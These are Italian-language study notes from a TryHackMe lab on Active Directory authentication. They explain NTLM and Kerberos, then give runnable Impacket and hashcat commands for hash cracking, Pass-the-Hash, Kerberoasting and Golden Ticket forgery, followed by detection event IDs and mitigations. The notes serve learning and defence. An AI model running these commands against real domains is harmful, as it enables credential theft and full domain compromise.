# Autenticazione AD — NTLM & Kerberos + attacchi

> Da THM "Intro to AD Authentication".

## Autenticazione vs Autorizzazione
- **Autenticazione:** prova chi sei ("Sei John") — viene prima
- **Autorizzazione:** cosa puoi fare (gruppi, ACL) — viene dopo

## NetNTLM (challenge-response)

Flusso: client → username al **servizio** → server manda **challenge** (nonce 16 byte) → client lo cifra con l'NT hash → server inoltra al DC → DC verifica. La password non transita mai (zero-knowledge proof).

- ✅ semplice, no sync orologio, fallback, workgroup
- ❌ no mutual auth (MITM), crypto debole (NTLMv1=DES, hash MD4 senza salt), **relay attack**, **Pass-the-Hash**
- Usato quando: DC irraggiungibile · accesso via **IP** invece di hostname · no SPN · sistemi non joined · legacy

```bash
# Auth NTLM a una share con Impacket
smbclient.py dominio/utente:'Password123!'@TARGET_IP
# nella shell: shares → use SHARE1 → get flag.txt
```

## Kerberos (ticket-based, default da Win2000)

Componenti: **KDC** (AS + TGS, sul DC) · **TGT** (ticket iniziale, cifrato con hash di **krbtgt**) · **ST** (service ticket) · **SPN** (associa servizio↔account).

Flusso: **AS-REQ** (username + timestamp cifrato con hash utente = pre-auth) → **AS-REP** (session key + TGT) → **TGS-REQ** (TGT + SPN + authenticator) → **TGS-REP** (ST cifrato con hash del servizio) → **AP-REQ** (ST presentato al servizio).

- ✅ mutual auth, no password in rete, SSO, ticket a tempo (~10h)
- ❌ richiede sync orologio (±5 min), KDC single point of failure, ticket attack, Kerberoasting

**ccache (Linux):** `/tmp/krb5cc_UID` · var env `KRB5CCNAME` · `klist` mostra i ticket · rubare un ccache = Pass-the-Ticket.

```bash
# Kerberos richiede l'hostname (SPN legati al DNS): aggiungilo a /etc/hosts
echo TARGET_IP SERVER1.dominio.loc >> /etc/hosts

# Richiedi un TGT e salvalo in ccache
getTGT.py dominio/utente:'Password' -dc-ip DC_IP

# Punta la variabile al ccache ottenuto
export KRB5CCNAME=utente.ccache

# Usa il ticket per autenticarti (hostname, non IP!)
smbclient.py dominio/utente@SERVER1.dominio.loc -k -no-pass -dc-ip DC_IP
```

## Attacchi all'autenticazione

### Crack hash NTLM (unsalted MD4 → velocissimo)
```bash
# Formato file: solo l'NT hash (4° campo di user:rid:LM:NT:::)
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 1000 hash.txt --show
```

### Pass-the-Hash (l'hash vale quanto la password)
```bash
# -hashes LM:NT — LM vuoto = aad3b435b51404eeaad3b435b51404ee
smbclient.py dominio/utente@TARGET_IP -hashes aad3b435b51404eeaad3b435b51404ee:63CF41DC25C04B8FB79E44B1DEF12C10
```

### Kerberoasting (ticket di servizio → crack offline)
```bash
# Enumera account con SPN e richiedi i TGS (già in formato hashcat)
GetUserSPNs.py dominio/utente:'Password' -dc-ip DC_IP -request

# Crack del TGS ($krb5tgs$23$...)
hashcat -m 13100 service_ticket.txt /usr/share/wordlists/rockyou.txt
```

### Golden Ticket (hash krbtgt → TGT falsificati per chiunque)
```bash
# Forgia un TGT da Administrator con hash krbtgt + SID dominio
ticketer.py -nthash HASH_KRBTGT -domain-sid S-1-5-21-... -domain dominio.loc Administrator

export KRB5CCNAME=Administrator.ccache
smbclient.py dominio/Administrator@SERVER1.dominio.loc -k -no-pass -dc-ip DC_IP
```
Valido finché la password krbtgt non viene resettata **due volte**.

### Altri attacchi (cenni)
**AS-REP Roasting** (pre-auth disabilitata → hash senza credenziali) · **Pass-the-Ticket** · **Overpass-the-Hash** (NT hash → TGT) · **Silver Ticket** (ST falsificato con hash del servizio, no KDC) · **NTLM Relay** · **Delegation abuse**.

## Detection (Event ID)

| Event ID | Significato | Uso |
|----------|-------------|-----|
| 4624 | Logon riuscito | PtH: Auth Package=NTLM, Logon Type=3, IP sorgente vuoto |
| 4625 | Logon fallito | Password spraying |
| 4768 | TGT richiesto | Kerbrute/enum Kerberos |
| 4769 | Service ticket richiesto | Kerberoasting: spike + RC4 (0x17) invece di AES (0x12) |
| 4771 | Pre-auth fallita | AS-REP Roasting / bruteforce |

## Mitigazioni
PtH → gruppo **Protected Users**, disabilita NTLM · Relay → **SMB signing**, EPA · Kerberoasting → password servizi forti/**gMSA** · Golden Ticket → proteggi/resetta krbtgt 2 volte · Spray → lockout policy + monitor 4625.
